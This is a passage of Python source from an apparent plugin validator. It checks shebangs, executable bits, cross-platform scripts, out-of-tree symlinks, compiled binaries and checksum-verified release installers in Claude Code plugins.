                    # (`_has_shebang(py_file)`) GUARANTEES a shebang is present, so
                    # cpv_codemod's `chmod-exec` transform (chmod +x a shebang file)
                    # is a 100%-deterministic clear. No OTHER "not executable"
                    # finding is shebang-gated (a `.sh`/`bin/` file may lack a
                    # shebang), so none is tagged — they stay INTEL per the
                    # conservative "unsure ⇒ leave it intel" rule. `warning()` does
                    # not forward fixable/fix_id, so add() is used directly.
                    report.add(
                        "WARNING",
                        f"scripts/{py_file.name} has shebang but is not executable — run: chmod +x scripts/{py_file.name}",
                        f"scripts/{py_file.name}",
                        fixable=True,
                        fix_id="chmod-exec",
                    )

    # Check shebangs on script files — scripts without shebangs may not run cross-platform
    shebang_extensions = {".py", ".sh", ".bash", ".rb", ".pl", ".php"}
    # __init__.py and _-prefixed files are module markers/internal modules — never need shebangs
    all_scripts = [
        f
        for f in scripts_dir.iterdir()
        if f.is_file()
        and f.suffix.lower() in shebang_extensions
        and f.name != "__init__.py"
        and not f.stem.startswith("_")
    ]
    scripts_missing_shebang = []
    for script in all_scripts:
        try:
            with open(script, errors="replace") as f:
                first_line = f.readline().rstrip("\n")
            # Issue #269: a non-executable .py file that only imports and defines
            # plain functions is a library module, not a script, so it needs no
            # shebang. Anything that runs code at import, or carries an exec
            # bit, is still a script and still needs one.
            if not first_line.startswith("#!") and not (script.suffix.lower() == ".py" and not IS_WINDOWS and not (script.stat().st_mode & 0o111) and _is_import_only_python_helper(script)):
                scripts_missing_shebang.append(script.name)
        except (OSError, UnicodeDecodeError):
            pass
    if scripts_missing_shebang:
        report.minor(
            f"Scripts missing shebang (e.g. #!/usr/bin/env python3): {', '.join(sorted(scripts_missing_shebang))}. Without a shebang, scripts may not run correctly across platforms.",
            "scripts/",
        )


# =============================================================================
# Cross-Platform Compatibility Validation
# =============================================================================

# Script extensions and their platform availability
# Each entry: extension -> (language_name, available_platforms, notes)
SCRIPT_PLATFORM_MAP: dict[str, tuple[str, set[str], str]] = {
    ".sh": ("Bash/Shell", {"macos", "linux"}, "Not natively available on Windows"),
    ".bash": ("Bash", {"macos", "linux"}, "Not natively available on Windows"),
    ".zsh": ("Zsh", {"macos"}, "Not standard on Linux or Windows"),
    ".fish": ("Fish shell", set(), "Requires separate installation on all platforms"),
    ".ps1": ("PowerShell", {"windows"}, "Requires pwsh installation on macOS/Linux"),
    ".bat": ("Windows Batch", {"windows"}, "Not available on macOS or Linux"),
    ".cmd": ("Windows Batch", {"windows"}, "Not available on macOS or Linux"),
    ".nix": ("Nix", {"linux"}, "Not standard on macOS or Windows"),
}

# Cross-platform script languages (available everywhere with standard install)
CROSSPLATFORM_EXTENSIONS = {
    ".py",  # Python — widely available
    ".js",  # Node.js — widely available
    ".ts",  # TypeScript (via tsx/ts-node) — widely available
    ".mjs",  # ES module JavaScript
    ".cjs",  # CommonJS JavaScript
    ".rb",  # Ruby — often pre-installed on macOS
}

# Compiled binary extensions by platform
BINARY_PLATFORM_SUFFIXES: dict[str, str] = {
    # macOS
    "-darwin-arm64": "macOS ARM64 (Apple Silicon)",
    "-darwin-amd64": "macOS x86_64 (Intel)",
    "-darwin-x86_64": "macOS x86_64 (Intel)",
    "-darwin-universal": "macOS Universal",
    "-macos-arm64": "macOS ARM64 (Apple Silicon)",
    "-macos-amd64": "macOS x86_64 (Intel)",
    "-macos-x86_64": "macOS x86_64 (Intel)",
    # Linux
    "-linux-arm64": "Linux ARM64",
    "-linux-amd64": "Linux x86_64",
    "-linux-x86_64": "Linux x86_64",
    # Windows
    "-windows-arm64.exe": "Windows ARM64",
    "-windows-amd64.exe": "Windows x86_64",
    "-windows-x86_64.exe": "Windows x86_64",
}

# Minimum recommended platform set for compiled binaries
RECOMMENDED_PLATFORMS = {
    "macOS ARM64 (Apple Silicon)",
    "macOS x86_64 (Intel)",
    "Linux x86_64",
}

# Shebang interpreters that mark a file as an interpreted script rather than a compiled binary.
# Matches `#!/usr/bin/env python3`, `#!/bin/bash`, `#!/usr/bin/python3.12`, etc.
# `\b(name)[\d.]*` allows versioned interpreters like python3 / python3.12 / node18.
_SCRIPT_SHEBANG_RE = re.compile(r"^#!.*\b(python|bash|sh|node|deno|ruby|perl|pwsh|fish|zsh|tclsh)[\d.]*\b")


def _file_has_script_shebang(path: Path) -> bool:
    """Return True if the file starts with a shebang pointing at a known interpreter.

    Used to distinguish portable extensionless scripts (e.g. ``bin/my-tool``
    starting with ``#!/usr/bin/env python3``) from genuine compiled binaries
    that happen to lack an extension.
    """
    try:
        with path.open("rb") as fh:
            head = fh.read(256)
    except (OSError, PermissionError):
        return False
    if not head.startswith(b"#!"):
        return False
    try:
        first_line = head.split(b"\n", 1)[0].decode("utf-8", errors="replace")
    except (UnicodeDecodeError, ValueError):
        return False
    return bool(_SCRIPT_SHEBANG_RE.match(first_line))


def _is_python_venv(dirpath: Path) -> bool:
    """Detect Python virtual environments by structural markers, not name.

    A directory is a venv if it contains pyvenv.cfg (created by python -m venv
    and virtualenv). This catches venvs regardless of name (.venv, .windows_venv,
    .virtualenv, my_env, etc.).
    """
    # pyvenv.cfg is the canonical marker — always created by venv/virtualenv
    if (dirpath / "pyvenv.cfg").is_file():
        return True
    # Fallback: bin/activate (Unix) or Scripts/activate.bat (Windows)
    if (dirpath / "bin" / "activate").is_file():
        return True
    if (dirpath / "Scripts" / "activate.bat").is_file():
        return True
    return False


def validate_bin_executables(plugin_root: Path, report: ValidationReport) -> None:
    """Validate bin/ directory — executables added to Bash tool's PATH (v2.1.91).

    Files in bin/ are invokable as bare commands from the Bash tool while the
    plugin is enabled. Files that look like executables (no extension, or script
    extensions) must be executable. Data files, libraries, and configs are skipped.
    """
    bin_dir = plugin_root / "bin"
    if not bin_dir.is_dir():
        return

    bin_files = [f for f in bin_dir.iterdir() if f.is_file()]
    if not bin_files:
        report.info("bin/ directory exists but is empty")
        return

    # FP issue #127: a gitignored-AND-untracked bin/ file (a macOS `.DS_Store`,
    # `Thumbs.db`, an editor temp file, `__pycache__`) never ships in
    # `git archive` / the publish tarball, so it should not be checked for the
    # exec bit. Compute the git-accurate unshipped set once (v2.126.26
    # semantics): a TRACKED file is still scanned even if gitignored (it ships),
    # an untracked+gitignored file is skipped, and a non-git tree (None) scans
    # everything (the present tree IS the artifact). FN-safe: a real tracked,
    # shipped non-executable script in bin/ still flags.
    unshipped = gitignored_unshipped_paths(plugin_root)

    # Extensions that indicate data/library files — skip executable check
    data_extensions = {
        ".dll",
        ".so",
        ".dylib",
        ".a",
        ".lib",
        ".o",
        ".obj",  # Libraries
        ".json",
        ".yaml",
        ".yml",
        ".toml",
        ".ini",
        ".cfg",  # Config
        ".txt",
        ".md",
        ".csv",
        ".log",  # Data/docs
        ".pem",
        ".crt",
        ".key",  # Certificates
        ".wasm",  # WebAssembly modules
    }
    # Extensions that indicate scripts — should be executable
    script_extensions = {".sh", ".bash", ".py", ".rb", ".pl", ".js", ".ts", ".ps1"}

    executable_count = 0
    for bin_file in bin_files:
        # FP issue #127: skip a gitignored-AND-untracked bin/ file — it does not
        # ship, so its exec bit is irrelevant. None ⇒ non-git tree ⇒ scan all.
        if unshipped is not None and path_is_unshipped(
            bin_file.relative_to(plugin_root).as_posix(), unshipped
        ):
            continue
        ext = bin_file.suffix.lower()
        if ext in data_extensions:
            continue  # Skip data/library files
        # Files with no extension or script extensions should be executable
        if ext == "" or ext in script_extensions:
            # os.access(..., X_OK) on Windows is unreliable: NTFS ACL checks
            # don't map to POSIX exec bits, and every file often reports as
            # executable. Skip the exec check on Windows to avoid false
            # positives/negatives; the user's chmod advice is Unix-only anyway.
            if IS_WINDOWS:
                executable_count += 1
                report.passed(
                    f"bin/{bin_file.name} present (exec bit not checked on Windows)",
                    f"bin/{bin_file.name}",
                )
            elif not os.access(bin_file, os.X_OK):
                report.minor(
                    f"bin/{bin_file.name} is not executable — if this is a command, run: chmod +x bin/{bin_file.name}",
                    f"bin/{bin_file.name}",
                )
            else:
                executable_count += 1
                report.passed(f"bin/{bin_file.name} is executable", f"bin/{bin_file.name}")

    if executable_count > 0:
        report.passed(f"bin/ directory: {executable_count} executable(s) found")


# ── Component-path symlink handling (CC v2.1.257) ────────────────────────────
# plugins-reference.md:833-841 documents exactly how Claude Code handles a
# symlink that sits at a plugin's declared/default component path (commands,
# agents, skills, hooks, mcpServers, lspServers, outputStyles, or any of the
# default component dirs):
#   - resolves WITHIN the plugin's own directory  -> preserved, works fine
#   - resolves elsewhere in the SAME marketplace   -> dereferenced (copied
#     into the cache), works fine
#   - resolves OUTSIDE the marketplace             -> skipped for security
#     (the component is silently refused at load)
#   - for --plugin-dir / local-path / command-source (copy mode) installs,
#     ONLY a symlink resolving within the plugin's own directory is kept —
#     everything else is skipped, marketplace or not.
# CPV cannot know at validate-time which install mode a plugin will use, so an
# out-of-plugin, out-of-marketplace target is CRITICAL (definitely refused
# either way); an out-of-plugin target with NO discoverable marketplace root
# is a non-blocking WARNING (would work from inside a real marketplace
# checkout, cannot be verified standalone, and is refused under
# --plugin-dir/local-path/command-source regardless).
_COMPONENT_PATH_FIELDS_FOR_SYMLINK_SCAN = (
    "commands",
    "agents",
    "skills",
    "hooks",
    "mcpServers",
    "lspServers",
    "outputStyles",
)
_DEFAULT_COMPONENT_DIRS_FOR_SYMLINK_SCAN = ("commands", "agents", "skills", "hooks")
_MARKETPLACE_ROOT_WALK_MAX_DEPTH = 6


def _find_marketplace_root(plugin_root: Path) -> Path | None:
    """Walk upward from ``plugin_root`` looking for an ancestor directory that
    itself carries ``.claude-plugin/marketplace.json`` — i.e. ``plugin_root``
    lives inside a marketplace checkout. Bounded walk; returns ``None`` when
    no such ancestor is found (plugin validated standalone).
    """
    current = plugin_root.parent
    for _ in range(_MARKETPLACE_ROOT_WALK_MAX_DEPTH):
        try:
            if (current / ".claude-plugin" / "marketplace.json").is_file():
                return current
        except OSError:
            return None
        parent = current.parent
        if parent == current:
            break
        current = parent
    return None


# Prune these directory NAMES during the whole-tree symlink walk (#w7 coordinator
# fix) — VCS/cache/scratch dirs that are never part of what CC copies into the
# cache as plugin content and that would otherwise flood the walk with noise.
_SYMLINK_WALK_PRUNE_DIR_NAMES = {".git", ".trashcan", "node_modules", ".venv"}


def _symlink_walk_prune(dirname: str) -> bool:
    return dirname in _SYMLINK_WALK_PRUNE_DIR_NAMES or dirname.endswith("_dev")


def _iter_declared_component_symlinks(
    plugin_root: Path, manifest: dict[str, Any]
) -> list[tuple[str, Path]]:
    """Yield ``(label, on-disk-path)`` for every symlink that matters: every
    declared/default component path (labelled by field) PLUS every symlink
    anywhere in the plugin tree (labelled by its relative path).

    plugins-reference.md:835-841 applies to ANY symlink inside the plugin
    directory when Claude Code copies it into the cache — not just the ones
    sitting at a declared component path. A symlinked skill/agent/command/hook
    reached only via a subdirectory (e.g. ``skills/foo/evil -> /outside``) is
    just as much at risk of silently vanishing at load time, so the whole tree
    is walked (bounded by the usual VCS/cache/scratch prune set).
    """
    found: list[tuple[str, Path]] = []
    seen: set[Path] = set()

    def _add(label: str, path: Path) -> None:
        if path not in seen:
            seen.add(path)
            found.append((label, path))

    for field in _COMPONENT_PATH_FIELDS_FOR_SYMLINK_SCAN:
        val = manifest.get(field)
        candidates: list[str] = []
        if isinstance(val, str):
            candidates.append(val)
        elif isinstance(val, list):
            candidates.extend(v for v in val if isinstance(v, str))
        for raw in candidates:
            rel = raw[2:] if raw.startswith("./") else raw
            candidate_path = plugin_root / rel
            if candidate_path.is_symlink():
                _add(f"{field}: {raw}", candidate_path)
    for dirname in _DEFAULT_COMPONENT_DIRS_FOR_SYMLINK_SCAN:
        default_path = plugin_root / dirname
        if default_path.is_symlink():
            _add(f"default {dirname}/ directory", default_path)

    # Gitignore-aware pruning (#227): a gitignored path never ships from a
    # git-based install (the marketplace path), so scanning it is wasted work
    # that can also surface false symlink findings from build artefacts — and
    # on a tree with a nested-ignored cargo target/ (98k entries, #226) the
    # name-only prune set lstat()ed every one of them. os.walk is kept rather
    # than GitignoreFilter.walk because this scan must SEE symlinks (which the
    # filter's walker drops) and hidden dirs like .claude/ (which it skips).
    # A LOCAL filter, not the module global: tests call this directly with
    # `_gi` unset, and the `if _gi else os.walk` convention would silently
    # degrade to a blind walk in exactly that case.
    # TRDD-AQDK6633: .gitignore may hide a symlink only in a repository git proves; else nothing is ignored.
    gi = GitignoreFilter(plugin_root, tracked_safe=True) if git_proves_tree(plugin_root) is None else _gi or GitignoreFilter(plugin_root)
    for dirpath, dirnames, filenames in os.walk(plugin_root, followlinks=False):
        current = Path(dirpath)
        # Prune BEFORE descending — os.walk honours in-place dirnames edits.
        # A symlinked subdirectory must still be REPORTED (checked below) even
        # though we never walk INTO it (followlinks=False already skips that).
        symlinked_subdirs = [d for d in dirnames if (current / d).is_symlink()]
        dirnames[:] = [d for d in dirnames if not _symlink_walk_prune(d) and not gi.is_dir_ignored(current / d)]
        for d in symlinked_subdirs:
            dpath = current / d
            if not gi.is_ignored(dpath):
                _add(dpath.relative_to(plugin_root).as_posix(), dpath)
        for f in filenames:
            fpath = current / f
            if fpath.is_symlink() and not gi.is_ignored(fpath):
                _add(fpath.relative_to(plugin_root).as_posix(), fpath)

    return found


def validate_component_symlinks(plugin_root: Path, report: ValidationReport) -> None:
    """CC v2.1.257 — evaluate every declared/default component-path symlink
    per the documented internal/marketplace/external resolution rules above.
    """
    manifest_path = plugin_root / ".claude-plugin" / "plugin.json"
    manifest: dict[str, Any] = {}
    if manifest_path.is_file():
        try:
            loaded = json.loads(manifest_path.read_text(encoding="utf-8"))
            if isinstance(loaded, dict):
                manifest = loaded
        except (OSError, json.JSONDecodeError):
            manifest = {}

    plugin_root_resolved = plugin_root.resolve()
    marketplace_root = _find_marketplace_root(plugin_root)
    marketplace_root_resolved = marketplace_root.resolve() if marketplace_root else None

    for label, symlink_path in _iter_declared_component_symlinks(plugin_root, manifest):
        try:
            rel_display = symlink_path.relative_to(plugin_root).as_posix()
        except ValueError:
            rel_display = str(symlink_path)
        try:
            target_resolved = symlink_path.resolve()
        except OSError:
            report.warning(
                f"{label} is a symlink whose target could not be resolved "
                "(broken link) — Claude Code will skip it at load time.",
                rel_display,
            )
            continue

        try:
            target_resolved.relative_to(plugin_root_resolved)
            continue  # internal — preserved as a relative symlink, works fine
        except ValueError:
            pass

        if marketplace_root_resolved is not None:
            try:
                target_resolved.relative_to(marketplace_root_resolved)
                continue  # elsewhere in the same marketplace — dereferenced, works fine
            except ValueError:
                report.critical(
                    f"{label} is a symlink resolving OUTSIDE the marketplace "
                    f"({target_resolved}) — Claude Code v2.1.257+ skips it for "
                    "security at load time (the component is silently refused).",
                    rel_display,
                )
                continue

        report.warning(
            f"{label} is a symlink resolving outside the plugin directory "
            f"({target_resolved}). Per plugins-reference.md this is preserved "
            "only when the plugin is installed from a marketplace whose "
            "checkout contains the target — cannot verify standalone, and a "
            "--plugin-dir / local-path / command-source install always skips it.",
            rel_display,
        )


# ── Release-asset installer detection (issue #117) ───────────────────────────
# A compiled-source plugin that ships its binaries as RELEASE ASSETS (out of
# tree) plus a checksum-verified installer is NOT "users will need to compile":
# the default install path is a sha256-verified prebuilt-binary download, with
# compiling only as a last-resort fallback. Committing multi-MB per-platform
# binaries into bin/ is the anti-pattern; the release-asset + installer model
# is the recommended distribution shape for a compiled helper. Detect it so the
# advisory compile WARNING does not fire on this legitimate class.
#
# Detection requires BOTH signals in the SAME installer script (kept narrow so
# a plain build script that merely runs `cargo build` cannot satisfy it):
#   (a) it DOWNLOADS a release asset — `gh release download`, OR a curl/wget of
#       a `.tar.gz`/`.tgz`/`.zip` (the release-tarball shape); and
#   (b) it VERIFIES the download — a `sha256`/`shasum`/`sha256sum -c` step.
# FN-safe: a Rust crate with no committed bin/ AND no such installer still WARNs
# (a build-only `install.sh` that compiles from source has no download+verify).
_INSTALLER_NAME_RE = re.compile(r"(?:^|[-_/])install[-_]?[a-z0-9]*\.sh$", re.IGNORECASE)
_RELEASE_DOWNLOAD_RE = re.compile(
    r"gh\s+release\s+download"  # gh CLI release-asset download
    r"|(?:curl|wget)\b[^\n]*\.(?:tar\.gz|tgz|zip)\b",  # curl/wget of a release tarball
    re.IGNORECASE,
)
_CHECKSUM_VERIFY_RE = re.compile(
    r"sha256sum\b|shasum\b|sha256\b|\.sha256\b",
    re.IGNORECASE,
)


def _has_release_asset_installer(plugin_root: Path) -> bool:
    """True iff the plugin ships an installer script that downloads a prebuilt
    release asset AND verifies it with a sha256 checksum (issue #117).

    Scans every ``install*.sh`` / ``*install*.sh`` in the tree (gitignore-aware
    when available). A match requires BOTH a release-download pattern and a
    checksum-verify pattern in the SAME file, so a build-from-source
    ``install.sh`` (no download/verify) does not qualify.
    """
    candidates: list[Path] = []
    walker = _gi.walk(plugin_root) if _gi else os.walk(plugin_root)
    for dirpath, _dirnames, filenames in walker:
        for filename in filenames:
            if _INSTALLER_NAME_RE.search(filename):
                candidates.append(Path(dirpath) / filename)
    for script in candidates:
        try:
            text = script.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        if _RELEASE_DOWNLOAD_RE.search(text) and _CHECKSUM_VERIFY_RE.search(text):
            return True
    return False


def validate_cross_platform(plugin_root: Path, report: ValidationReport) -> None:
    """Validate cross-platform compatibility of plugin scripts and binaries.

    Checks:
    1. Scripts using platform-specific languages get warnings
    2. Compiled source code without binaries or build script = MAJOR error
    3. Compiled binaries should cover all major platforms
    """
    # Collect all files across the entire plugin tree
    platform_specific_scripts: dict[str, list[str]] = {}  # ext -> [relative paths]
    compiled_source_files: dict[str, list[str]] = {}  # lang -> [relative paths]
    all_files: list[str] = []

    # Compiled language source extensions and their build system markers
    compiled_languages: dict[str, tuple[str, list[str]]] = {
        ".rs": ("Rust", ["Cargo.toml", "Cargo.lock"]),
        ".go": ("Go", ["go.mod", "go.sum"]),
        ".c": ("C", ["Makefile", "CMakeLists.txt", "meson.build"]),
        ".cpp": ("C++", ["Makefile", "CMakeLists.txt", "meson.build"]),
        ".cc": ("C++", ["Makefile", "CMakeLists.txt", "meson.build"]),
        ".cxx": ("C++", ["Makefile", "CMakeLists.txt", "meson.build"]),
        ".swift": ("Swift", ["Package.swift"]),
        ".zig": ("Zig", ["build.zig"]),
        # C# / .NET — markers are GLOBS (project name varies), matched glob-aware below.
        ".cs": ("C#", ["*.csproj", "*.sln", "global.json", "Directory.Build.props"]),
        ".fs": ("F#", ["*.fsproj", "*.sln", "global.json"]),
        # C: also a Zig/Meson build; kept with the existing C markers plus Autotools.
        ".m": ("Objective-C", ["Makefile", "CMakeLists.txt", "*.xcodeproj", "Package.swift"]),
    }

    # Directories to always skip (build artifacts, caches, developer tooling)
    skip_dirs = {
        "__pycache__",
        "node_modules",
        "dist",
        "build",
        "target",
        ".eggs",
        "git-hooks",  # git hooks are developer tooling, not end-user components
        "tests",  # test fixtures may contain platform-specific scripts
        "fixtures",
    }

    # Use gitignore-aware walk to skip ignored files and directories
    for dirpath, dirnames, filenames in _gi.walk(plugin_root, skip_dirs=skip_dirs) if _gi else os.walk(plugin_root):
        if not _gi:
            # Fallback filtering when gitignore filter not initialized
            dirnames[:] = [
                d
                for d in dirnames
                if not d.startswith(".") and d not in skip_dirs and not _is_python_venv(Path(dirpath) / d)
            ]
        rel_dir = Path(dirpath).relative_to(plugin_root)

        for filename in filenames:
            ext = Path(filename).suffix.lower()
            rel_path = str(rel_dir / filename) if str(rel_dir) != "." else filename
            all_files.append(rel_path)

            if ext in SCRIPT_PLATFORM_MAP:
                platform_specific_scripts.setdefault(ext, []).append(rel_path)

            if ext in compiled_languages:
                lang_name = compiled_languages[ext][0]
                compiled_source_files.setdefault(lang_name, []).append(rel_path)

    # --- 1. Report platform-specific interpreted scripts ---
    # When a script has a portable fallback in the same directory (same stem with a
    # cross-platform extension, e.g. install.sh + install.py + install.ps1), demote
    # the warning to INFO since the user has covered the gap. This avoids the surprise
    # of getting a warning for portable POSIX shell scripts that ship alongside Python
    # or PowerShell wrappers.
    def _has_portable_fallback(rel_path: str, all_paths: list[str]) -> bool:
        p = Path(rel_path)
        stem = p.stem
        parent = str(p.parent)
        fallback_extensions = {".py", ".js", ".ts", ".rb", ".ps1"}
        for other in all_paths:
            op = Path(other)
            if op == p:
                continue
            if str(op.parent) == parent and op.stem == stem and op.suffix.lower() in fallback_extensions:
                return True
        return False

    if platform_specific_scripts:
        for ext, paths in platform_specific_scripts.items():
            lang_name, platforms, note = SCRIPT_PLATFORM_MAP[ext]
            covered_paths = [p for p in paths if _has_portable_fallback(p, all_files)]
            uncovered_paths = [p for p in paths if p not in covered_paths]
            if covered_paths:
                report.info(
                    f"Found {len(covered_paths)} {lang_name} script(s) ({ext}) with portable fallback "
                    f"(.py/.ps1/etc.) in the same directory — cross-platform coverage already in place."
                )
            if uncovered_paths:
                if platforms:
                    platforms_str = ", ".join(sorted(platforms))
                    report.warning(
                        f"Found {len(uncovered_paths)} {lang_name} script(s) ({ext}) — only natively available on {platforms_str}. {note}. Consider providing cross-platform alternatives or documenting requirements.",
                    )
                else:
                    report.warning(
                        f"Found {len(uncovered_paths)} {lang_name} script(s) ({ext}) — {note}. Consider providing cross-platform alternatives.",
                    )
    else:
        has_scripts = any(
            any(f.endswith(ext) for ext in CROSSPLATFORM_EXTENSIONS)
            for _, _, files in (_gi.walk(plugin_root, skip_dirs=skip_dirs) if _gi else os.walk(plugin_root))
            for f in files
        )
        if has_scripts:
            report.passed("All scripts use cross-platform languages")

    # Issue #185 §2/§3 — a shipped binary is opaque to CPV's five security
    # scanners, so the ATTESTATION is the audit trail that ties the shipped bytes
    # to a source revision. An unattested binary blocks (MAJOR) for every plugin:
    # `cpv.canon` is retired (owner src/ ruling 2026-11-28, TRDD-NFKQ65E1), so
    # there is no declared exception that can downgrade it to a WARNING.
    # `attest --emit` makes compliance mechanical.
    from cpv_binary_attestation import verify_attestations  # noqa: PLC0415

    for _rule_id, _message in verify_attestations(plugin_root):
        report.major(_message)

    # Owner src/ ruling 2026-11-28 (TRDD-NFKQ65E1): the plugin must ship binaries for all
    # platforms in bin/, so the old RC-PLATFORM-BLOAT / RC-PLATFORM-DELIVERY-OK reporting
    # (which called that shape bloat) is gone; the coverage check in section 3 enforces it.
    #
    # Issue #185 §5/§6/§7 — the three remaining holes the canon opened.
    #
    # §5 extracted-repo rot: `cpv.strip.extract[]` records {path,url,sha} for the
    # source moved out of the tree, and nothing ever checked those still resolve.
    # The network probe is OPT-IN (`network=False` here) because an offline or
    # pre-install scan must never fail on connectivity — but a check that could
    # not run must not read as clean either, so an unverified record emits an
    # explicit INFO rather than silence.
    #
    # §6 licence gating: shipping only a binary drops the source tree's LICENSE,
    # so the artifact users install can carry no licence at all.
    #
    # §7 build-graph role: the compiled-source rule keys on file EXTENSION, so a
    # `dist/` bundle whose source is `.ts` was never caught. This classifies by
    # ROLE (build input vs output) instead, closing the extension-blind case.
    from cpv_ship_canon import (  # noqa: PLC0415
        verify_bin_has_source,
        verify_binary_licences,
        verify_build_roles,
        verify_extract_records,
        verify_tracked_regenerable,
    )

    for _rule_id, _message in (
        *verify_extract_records(plugin_root),
        *verify_binary_licences(plugin_root),
        *verify_build_roles(plugin_root),
        # RC-TRACKED-REGENERABLE (owner src/ ruling 2026-11-28, TRDD-NFKQ65E1): src/ builds into
        # bin/; dependency dirs, caches and compile intermediates are regenerable and must not ship.
        *verify_tracked_regenerable(plugin_root),
    ):
        if _rule_id == "RC-EXTRACT-UNVERIFIED":
            report.info(_message)
        else:
            report.major(_message)

    # RC-BIN-WITHOUT-SRC / RC-SRC-OUTSIDE-SRC (owner src/ ruling 2026-11-28, TRDD-NFKQ65E1): the
    # inverse of RC-TRACKED-REGENERABLE — compiled binaries ship in bin/ but the source that builds
    # them is not git-tracked under src/. Severity differs per rule: absent source is major, misplaced
    # source is a warning.
    for _rule_id, _message in verify_bin_has_source(plugin_root):
        if _rule_id == "RC-BIN-WITHOUT-SRC":
            report.major(_message)
        else:
            report.warning(_message)

    # RC-MIXED-COMPILED (issue #175 Phase 3): a script-primary plugin (pipeline
    # profile `standard`) that ALSO ships a compiled component. CPV deliberately
    # does NOT invent a new profile for this — the compiled component is already
    # gated language-agnostically by the compiled-source/bin/ checks below and the
    # generated publish.py G2e self-detecting build gate. This INFO just surfaces
    # that CPV recognized the mixed-language shape (so the author knows the
    # compiled part is covered). Informational + non-blocking.
    # `standard_profile_ships_compiled` returns False for the submodule-build /
    # binary-release profiles (those ARE compiled profiles — no note needed).
    from cpv_pipeline_profile import standard_profile_ships_compiled  # noqa: PLC0415

    if standard_profile_ships_compiled(plugin_root):
        report.info(
            "RC-MIXED-COMPILED: this plugin ships a compiled component alongside a script-primary "
            "pipeline (profile: standard). Its compiled build is covered by the compiled-source/bin/ "
            "checks and the publish.py build gate regardless of profile — no separate compiled "
            "pipeline profile is required."
        )

    # --- 2. Check compiled source code has binaries or build script ---
    if compiled_source_files:
        # Search for bin/ directories recursively, skip gitignored paths
        bin_dirs = list(_gi.rglob("bin") if _gi else plugin_root.rglob("bin"))
        has_bin = any(d.is_dir() and any(d.iterdir()) for d in bin_dirs)

        # Issue #117: a checksum-verified release-asset installer means the
        # binaries ARE shipped (just out of tree), so "users will need to
        # compile" is false. Computed once here (not per-language) — it's a
        # whole-plugin property. When present, the compile WARNING is demoted
        # to INFO. FN-safe: a build-only install.sh (compiles from source, no
        # download+verify) does NOT satisfy _has_release_asset_installer, so a
        # genuinely compile-required plugin still WARNs.
        ships_release_binaries = _has_release_asset_installer(plugin_root)

        for lang_name, source_paths in compiled_source_files.items():
            # Find expected build system files for this language
            expected_build_files: set[str] = set()
            for ext, (ln, build_markers) in compiled_languages.items():
                if ln == lang_name:
                    expected_build_files.update(build_markers)

            # Build the set of directories to search for build markers/scripts:
            # the plugin root PLUS every ancestor directory of an actual
            # compiled-source file for this language (the source paths are
            # plugin-root-relative, e.g. "tools/memgrep/src/main.rs"). A crate
            # bundled under a non-standard root (tools/<crate>/) keeps its
            # Cargo.toml / build.sh next to its src/, so a root-only check
            # falsely reports "no build script" (issue #75 class 5). This only
            # WIDENS the lookup to the dirs that contain (or sit above) the
            # source — it does NOT exempt the dir from RC-NONSTD-DIR-001, and it
            # is FN-safe: a crate with no marker anywhere from its dir up to root
            # still reports MAJOR.
            search_dirs: set[Path] = {plugin_root}
            for rel in source_paths:
                d = (plugin_root / rel).parent
                # Climb from the source file's directory up to (not past) the
                # plugin root. `plugin_root in d.parents` is the provably-
                # terminating bound: once d == plugin_root we add it and stop.
                while plugin_root in d.parents or d == plugin_root:
                    search_dirs.add(d)
                    if d == plugin_root:
                        break
                    d = d.parent

            # Check if build system files exist in any of those directories.
            # Markers may be exact filenames (Cargo.toml, go.mod) OR globs (*.csproj
            # for C#, *.fsproj for F#) — the project-file name varies per project.
            has_build_system = any(
                (next(d.glob(bf), None) is not None) if "*" in bf else (d / bf).exists()
                for d in search_dirs
                for bf in expected_build_files
            )

            # Check for a generic build/install script in any of those directories.
            _generic_build_scripts = [
                "build.sh",
                "install.sh",
                "setup.sh",
                "compile.sh",
                "build.py",
                "install.py",
                "setup.py",
                "Makefile",
                "justfile",
                "Taskfile.yml",
            ]
            has_build_script = any((d / s).exists() for d in search_dirs for s in _generic_build_scripts)

            if has_bin:
                report.info(f"Found {len(source_paths)} {lang_name} source file(s) with compiled binaries in bin/")
            elif has_build_system or has_build_script:
                if ships_release_binaries:
                    # Issue #117: binaries shipped as checksum-verified release
                    # assets — default install path downloads a prebuilt binary,
                    # compiling is only a fallback. Not a "must compile" case.
                    report.info(
                        f"Found {len(source_paths)} {lang_name} source file(s) with build system; prebuilt "
                        "binaries are shipped as checksum-verified release assets via an installer script "
                        "(out-of-tree distribution — no in-tree compile required)."
                    )
                else:
                    report.warning(
                        f"Found {len(source_paths)} {lang_name} source file(s) with build system but no pre-compiled binaries in bin/. Users will need to compile before use."
                    )
            else:
                report.major(
                    f"Found {len(source_paths)} {lang_name} source file(s) but no compiled binaries in bin/ and no build script (build.sh, install.sh, Makefile, etc.). Provide pre-compiled binaries or a build/install script."
                )

    # --- 3. Check compiled binaries platform coverage ---
    # Search for bin/ directories recursively, skip gitignored paths
    all_bin_dirs = []
    for d in _gi.rglob("bin") if _gi else plugin_root.rglob("bin"):
        if not d.is_dir():
            continue
        # Also skip venvs detected structurally
        rel_parts = d.relative_to(plugin_root).parts[:-1]
        if any(_is_python_venv(plugin_root / Path(*rel_parts[: i + 1])) for i in range(len(rel_parts))):
            continue
        all_bin_dirs.append(d)
    if not all_bin_dirs:
        return

    binary_files: list[str] = []
    detected_platforms: set[str] = set()
    base_names: set[str] = set()

    for bin_dir in all_bin_dirs:
        for item in bin_dir.rglob("*"):
            if not item.is_file():
                continue
            name = item.name
            rel_path = str(item.relative_to(plugin_root))

            for suffix, platform_name in BINARY_PLATFORM_SUFFIXES.items():
                if suffix in name.lower():
                    binary_files.append(rel_path)
                    detected_platforms.add(platform_name)
                    base = name[: name.lower().index(suffix.split("-")[0] + "-")]
                    if base.endswith("-"):
                        base = base[:-1]
                    base_names.add(base)
                    break
            else:
                if not item.suffix and os.access(item, os.X_OK):
                    # Skip portable interpreted scripts (Python/Bash/Node/etc.) — they have a
                    # shebang and run on every platform without compilation. Treating them as
                    # compiled binaries produces false-positive "missing platform suffix" warnings.
                    if _file_has_script_shebang(item):
                        continue
                    binary_files.append(rel_path)
                    base_names.add(name)
                elif item.suffix == ".exe":
                    binary_files.append(rel_path)
                    detected_platforms.add("Windows")
                    base_names.add(item.stem)
                elif item.suffix in {".dylib", ".so"}:
                    binary_files.append(rel_path)
                    if item.suffix == ".dylib":
                        detected_platforms.add("macOS")
                    else:
                        detected_platforms.add("Linux")

    if not binary_files:
        return

